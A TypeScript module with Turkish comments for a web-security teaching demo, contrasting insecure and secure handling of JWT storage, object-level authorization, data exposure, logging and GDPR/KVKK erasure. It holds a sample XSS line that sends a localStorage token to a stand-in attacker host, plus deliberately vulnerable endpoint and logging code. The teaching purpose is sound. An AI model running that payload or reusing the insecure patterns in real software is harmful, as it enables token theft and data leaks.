/**
 * Tüm zafiyet demonstrasyonları burada yer almaktadır.
 * Her fonksiyon, ne olduğunu ve nedenini açıklayan bir DemoResult döndürür.
 */

import type { DemoResult } from "./types";
import { activeUsers, deleteUser, mockUsers, resetUsers } from "./mockStore";

// ─── 1. LocalStorage JWT (Güvensiz) vs HttpOnly Cookie (Güvenli) ──────────────

export function demoLocalStorageRisk(): DemoResult {
  // ZAFİYET: JWT'yi localStorage'da saklamak, sayfada çalışan herhangi bir
  // JavaScript'e onu ifşa eder. XSS saldırısı tokeni kolayca çalabilir.
  const fakeJwt =
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" +
    ".eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJhbGljZSIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTcwMDAwMDAwMH0" +
    ".IMZA_BURAYA";

  localStorage.setItem("jwt_token", fakeJwt);
  const stolen = localStorage.getItem("jwt_token");

  return {
    type: "vulnerable",
    title: "LocalStorage JWT Depolama — XSS ile Token Çalındı",
    description:
      "JWT, localStorage'a yazıldı ve hemen geri okundu — tam olarak kötü niyetli bir XSS JavaScript'inin yapacağı şey. " +
      "Sayfaya enjekte edilen herhangi bir script (reklam, CDN ele geçirme, yansıyan XSS) " +
      "localStorage.getItem('jwt_token') çağırarak tokeni saldırganın sunucusuna iletebilir.",
    payload: `// Sayfaya enjekte edilen saldırgan XSS yükü:\nfetch('https://evil.example.com/cal?token=' + localStorage.getItem('jwt_token'));`,
    response: `Token localStorage'dan başarıyla çalındı:\n${stolen}`,
  };
}

export function demoSecureCookie(): DemoResult {
  // GÜVENLİ: HttpOnly çerezler document.cookie tarafından görünmez ve
  // JavaScript tarafından hiç okunamaz. Tarayıcı bunları otomatik olarak
  // aynı kaynaklı isteklere ekler; sunucu Secure + SameSite bayraklarıyla ayarlar.

  const setCookieHeader =
    "Set-Cookie: session=<imzalı-oturum-id>; HttpOnly; Secure; SameSite=Strict; Path=/; Max-Age=3600";

  const cookieAttempt = document.cookie;

  return {
    type: "secure",
    title: "HttpOnly Cookie — JavaScript Token'a Erişemiyor",
    description:
      "Sunucu, oturum çerezini HttpOnly bayrağıyla ayarlar. Saldırgan JavaScript enjekte etse bile " +
      "document.cookie onu asla göstermez — tarayıcı bunu işletim sistemi düzeyinde zorlar. " +
      "HttpOnly'yi Secure ve SameSite=Strict ile birleştirmek üç ana çerez saldırı vektörünü kapatır.",
    payload: `// Express sunucu taraflı kod (Node.js):\nres.cookie('session', imzaliOturumId, {\n  httpOnly: true,    // ← JS bu çerezi okuyamaz\n  secure: true,      // ← Yalnızca HTTPS\n  sameSite: 'strict',// ← CSRF saldırısını engeller\n  maxAge: 3600000,\n});`,
    response: `Sunucu yanıt başlığı:\n${setCookieHeader}\n\nSaldırganın XSS denemesi:\ndocument.cookie → "${cookieAttempt || "(boş — HttpOnly çerezler JS'den gizlenir)"}"`,
  };
}

// ─── 2. BOLA — Bozuk Nesne Düzeyi Yetkilendirme ──────────────────────────────

export function demoBOLA(loggedInUserId: number): DemoResult {
  // ZAFİYET: Endpoint, arayanın o kaynağı görmeye yetkili olup olmadığını
  // kontrol etmeden, verilen ID ile herhangi bir kullanıcının verilerini döndürür.
  // Bob (id=2), yalnızca URL'deki ID'yi değiştirerek Alice'in profilini (id=1) isteyebilir.

  const targetId = loggedInUserId === 1 ? 2 : 1;
  const victim = mockUsers.find((u) => u.id === targetId);

  return {
    type: "vulnerable",
    title: "BOLA — Yetkisiz Nesne Erişimi",
    description:
      `Siz #${loggedInUserId} numaralı kullanıcısınız. Güvensiz endpoint, herhangi bir yetkilendirme ` +
      `kontrolü yapmadan #${targetId} numaralı kullanıcının tam kaydını döndürdü. ` +
      "BOLA (OWASP API1), en yaygın API zafiyet sınıfıdır. " +
      "Saldırganın URL'deki ID'leri denemesi yeterlidir.",
    payload: `GET /api/guvensiz/kullanicilar/${targetId}\nYetkilendirme: Bearer <kendi-tokenınız>\n\n// Sunucu kodu (GÜVENSİZ):\napp.get('/api/guvensiz/kullanicilar/:id', (req, res) => {\n  const user = db.bul(req.params.id); // sahiplik kontrolü yok!\n  res.json(user);\n});`,
    response: JSON.stringify(victim, null, 2),
  };
}

export function demoFixedAuthorization(loggedInUserId: number): DemoResult {
  // GÜVENLİ: Endpoint, herhangi bir veri döndürmeden önce req.user.id'nin
  // istenen :id ile eşleştiğini doğrular. Yöneticiler herhangi bir kaydına erişebilir.
  const targetId = loggedInUserId === 1 ? 2 : 1;
  const requester = mockUsers.find((u) => u.id === loggedInUserId)!;
  const isAdmin = requester.role === "admin";

  if (!isAdmin && requester.id !== targetId) {
    return {
      type: "secure",
      title: "Düzeltilmiş Yetkilendirme — Erişim Reddedildi",
      description:
        `Siz #${loggedInUserId} numaralı kullanıcısınız (${requester.role === "admin" ? "yönetici" : "kullanıcı"}). ` +
        "Güvenli endpoint, kimliğinizi istenen kaynakla karşılaştırdı ve isteği reddetti. " +
        "Bu kaynağa yalnızca kaynak sahibi veya yönetici erişebilir.",
      payload: `GET /api/guvenli/kullanicilar/${targetId}\n\n// Sunucu kodu (GÜVENLİ):\napp.get('/api/guvenli/kullanicilar/:id', kimlikDogrula, (req, res) => {\n  const istenenId = parseInt(req.params.id);\n  if (req.user.id !== istenenId && req.user.role !== 'admin') {\n    return res.status(403).json({ hata: 'Erişim Yasak' });\n  }\n  res.json(temizle(db.bul(istenenId)));\n});`,
      response: `HTTP 403 Yasak\n{ "hata": "Bu kaynağa erişim yetkiniz bulunmamaktadır." }`,
    };
  }

  const target = mockUsers.find((u) => u.id === targetId);
  return {
    type: "secure",
    title: "Düzeltilmiş Yetkilendirme — Yönetici Erişimi Onaylandı",
    description: `Siz yöneticisiniz (#${loggedInUserId}), bu nedenle istek onaylandı. Yalnızca güvenli alanlar döndürülüyor.`,
    payload: `GET /api/guvenli/kullanicilar/${targetId} (yönetici yetkisiyle)`,
    response: JSON.stringify(
      { id: target!.id, username: target!.username, email: target!.email, role: target!.role },
      null,
      2
    ),
  };
}

// ─── 3. Aşırı Veri İfşası vs Veri Minimizasyonu ──────────────────────────────

export function demoExcessiveDataExposure(loggedInUserId: number): DemoResult {
  // ZAFİYET: API, tam ORM/model nesnesini serileştirir ve gönderir.
  // TC kimlik no, maaş, kredi kartı ve şifreler gibi hassas alanlar
  // yanıtı ele geçiren veya inceleyen herkese ifşa olur.
  const user = mockUsers.find((u) => u.id === loggedInUserId)!;

  return {
    type: "vulnerable",
    title: "Aşırı Veri İfşası — Tam Kullanıcı Nesnesi Sızdı",
    description:
      "Sunucu, TC kimlik no, maaş, kredi kartı numarası, düz metin şifre ve ev adresi dahil " +
      "tüm veritabanı kaydını döndürdü. " +
      "Bu, OWASP API3 ve KVKK/GDPR Madde 5(1)(c)'yi (veri minimizasyonu) ihlal eder. " +
      "İstemci arayüzü bu alanları gizlese bile tarayıcı Geliştirici Araçları → Ağ sekmesinden görünürler.",
    payload: `GET /api/guvensiz/profil\n\n// Sunucu kodu (GÜVENSİZ):\napp.get('/api/guvensiz/profil', kimlikDogrula, (req, res) => {\n  const user = db.bul(req.user.id);\n  res.json(user); // tüm model — tc, maas, krediKarti dahil\n});`,
    response: JSON.stringify(user, null, 2),
  };
}

export function demoDataMinimization(loggedInUserId: number): DemoResult {
  // GÜVENLİ: Yalnızca istemcinin profil arayüzü için gerçekten ihtiyaç
  // duyduğu alanları döndür. Hassas alanları asla serileştirme.
  const user = mockUsers.find((u) => u.id === loggedInUserId)!;
  const minimized = {
    id: user.id,
    kullaniciAdi: user.username,
    eposta: user.email,
    rol: user.role,
  };

  return {
    type: "secure",
    title: "Veri Minimizasyonu — Yalnızca Gerekli Alanlar Döndürüldü",
    description:
      "Sunucu, profil arayüzünün ihtiyaç duyduğu alanları seçmek için açık bir izin listesi kullanır " +
      "(id, kullaniciAdi, eposta, rol). " +
      "TC kimlik no, maaş, kredi kartı, şifre, adres ve telefon sunucudan asla çıkmaz. " +
      "Bu, KVKK/GDPR Madde 5(1)(c) ve OWASP API3 en iyi uygulamalarını takip eder.",
    payload: `GET /api/guvenli/profil\n\n// Sunucu kodu (GÜVENLİ):\nconst IZINLI = ['id', 'kullaniciAdi', 'eposta', 'rol'];\napp.get('/api/guvenli/profil', kimlikDogrula, (req, res) => {\n  const user = db.bul(req.user.id);\n  const guvenli = Object.fromEntries(\n    IZINLI.map(k => [k, user[k]])\n  );\n  res.json(guvenli);\n});`,
    response: JSON.stringify(minimized, null, 2),
  };
}

// ─── 4. Güvensiz Loglama vs Güvenli Loglama ──────────────────────────────────

export function demoUnsafeLogging(loggedInUserId: number): DemoResult {
  // ZAFİYET: Tüm istek gövdelerini, kimlik doğrulama tokenlerini veya
  // kullanıcı nesnelerini loglamak, kişisel verileri ve sırları log dosyalarına yazar.
  const user = mockUsers.find((u) => u.id === loggedInUserId)!;
  const fakeToken = "eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWxpY2UiLCJwYXNzd29yZCI6InBhc3N3b3JkMTIzIn0.IMZA";

  const logLines = [
    `[2024-01-15T10:23:45Z] BİLGİ  POST /api/giris`,
    `[2024-01-15T10:23:45Z] HATA AYIKLA İstek gövdesi: { kullaniciAdi: "${user.username}", sifre: "${user.password}" }`,
    `[2024-01-15T10:23:45Z] HATA AYIKLA Oluşturulan token: ${fakeToken}`,
    `[2024-01-15T10:23:45Z] BİLGİ  Kullanıcı nesnesi: ${JSON.stringify(user)}`,
    `[2024-01-15T10:23:45Z] BİLGİ  Giriş başarılı`,
  ];

  return {
    type: "vulnerable",
    title: "Güvensiz Loglama — KVK ve Kimlik Bilgileri Loga Yazıldı",
    description:
      "Sunucu, log akışına düz metin şifreyi, tam JWT'yi, TC kimlik no'yu, kredi kartını ve maaşı yazdı. " +
      "Log dosyaları genellikle üçüncü taraf SIEM sağlayıcılarına gönderilir, şifrelenmeden saklanır " +
      "veya operasyon personeli tarafından erişilebilir — bu da ciddi bir veri ihlali vektörü oluşturur.",
    payload: `// Güvensiz Express middleware:\napp.use((req, res, next) => {\n  logger.debug('İstek gövdesi:', req.body);   // şifreleri logluyor!\n  logger.debug('Token:', req.headers.authorization); // JWT'leri logluyor!\n  next();\n});\n\nlogger.info('Kullanıcı:', JSON.stringify(user)); // KVK'yı logluyor!`,
    logOutput: logLines,
  };
}

export function demoSafeLogging(loggedInUserId: number): DemoResult {
  // GÜVENLİ: Yalnızca hassas olmayan meta verileri logla. KVK, şifreler,
  // tokenler ve finansal verileri maskele veya atla.
  const user = mockUsers.find((u) => u.id === loggedInUserId)!;

  const logLines = [
    `[2024-01-15T10:23:45Z] BİLGİ  POST /api/giris  korelasyonId=req-7f3a`,
    `[2024-01-15T10:23:45Z] BİLGİ  Kimlik doğrulama denemesi  kullaniciAdi="${user.username}" ip="203.0.113.42"`,
    `[2024-01-15T10:23:45Z] BİLGİ  Giriş başarılı  kullaniciId=${user.id} rol="${user.role}"`,
    `  ↳ sifre=[GİZLENDİ]  token=[GİZLENDİ]  tcKimlik=[GİZLENDİ]  krediKarti=[GİZLENDİ]`,
  ];

  return {
    type: "secure",
    title: "Güvenli Loglama — Yalnızca Hassas Olmayan Meta Veriler Kaydedildi",
    description:
      "Sunucu yalnızca kullanıcı adını (şifre değil), kullanıcı ID'sini, rolü ve IP adresini loglar. " +
      "Tüm hassas alanlar [GİZLENDİ] ile değiştirilir. " +
      "Bir korelasyon ID'si, kullanıcı verilerini ifşa etmeden istek loglarını birbirine bağlar.",
    payload: `// Güvenli loglama yardımcısı:\nconst GİZLİ = ['sifre','tcKimlik','krediKarti','maas','token'];\nfunction gizle(obj) {\n  return Object.fromEntries(\n    Object.entries(obj).map(([k, v]) =>\n      [k, GİZLİ.includes(k) ? '[GİZLENDİ]' : v]\n    )\n  );\n}\nlogger.info('Giriş', gizle({ kullaniciAdi, kullaniciId, rol, ip }));`,
    logOutput: logLines,
  };
}

// ─── 5. KVKK / GDPR Silinme Hakkı ────────────────────────────────────────────

export function demoDeleteUser(loggedInUserId: number): DemoResult {
  // GDPR Madde 17 / KVKK Madde 7: Veri sahibi, kişisel verilerinin silinmesini
  // talep etme hakkına sahiptir. Veri sorumlusu, yasal bir saklama gerekçesi
  // olmadıkça bunu derhal yerine getirmelidir.
  resetUsers();
  const user = activeUsers.find((u) => u.id === loggedInUserId)!;
  const username = user?.username ?? "bilinmiyor";

  const deleted = deleteUser(loggedInUserId);

  const remaining = activeUsers.map((u) => ({ id: u.id, kullaniciAdi: u.username }));

  return {
    type: "secure",
    title: `Silinme Hakkı — #${loggedInUserId} Numaralı Kullanıcı (${username}) Silindi`,
    description: deleted
      ? `"${username}" kullanıcısına ait tüm kişisel veriler bellekten kalıcı olarak silindi. ` +
        "Gerçek bir sistemde bu işlem şunları da kapsardı: veritabanı satırları, " +
        "yedek anlık görüntüler (zamanlama dahilinde), analiz tanımlayıcıları, " +
        "e-posta listeleri ve KVKK Madde 7 / GDPR Madde 17 uyarınca üçüncü taraf veri işleyici kayıtları."
      : "Kullanıcı zaten silinmiş.",
    payload: `DELETE /api/kullanicilar/${loggedInUserId}\n\n// Sunucu kodu:\napp.delete('/api/kullanicilar/:id', kimlikDogrula, yetkilendir('sahip-veya-yonetici'), async (req, res) => {\n  await db.kullanicilar.sil({ where: { id: req.params.id } });\n  await denetimLogu.kaydet({\n    islem: 'SİLİNME_HAKKI',\n    konu: req.params.id,\n    zaman: new Date(),\n  });\n  res.json({ mesaj: 'Tüm kişisel veriler silindi.' });\n});`,
    response: `HTTP 200 Tamam\n{ "mesaj": "\\"${username}\\" kullanıcısına ait kişisel veriler silindi." }\n\nKalan aktif kullanıcılar:\n${JSON.stringify(remaining, null, 2)}`,
  };
}
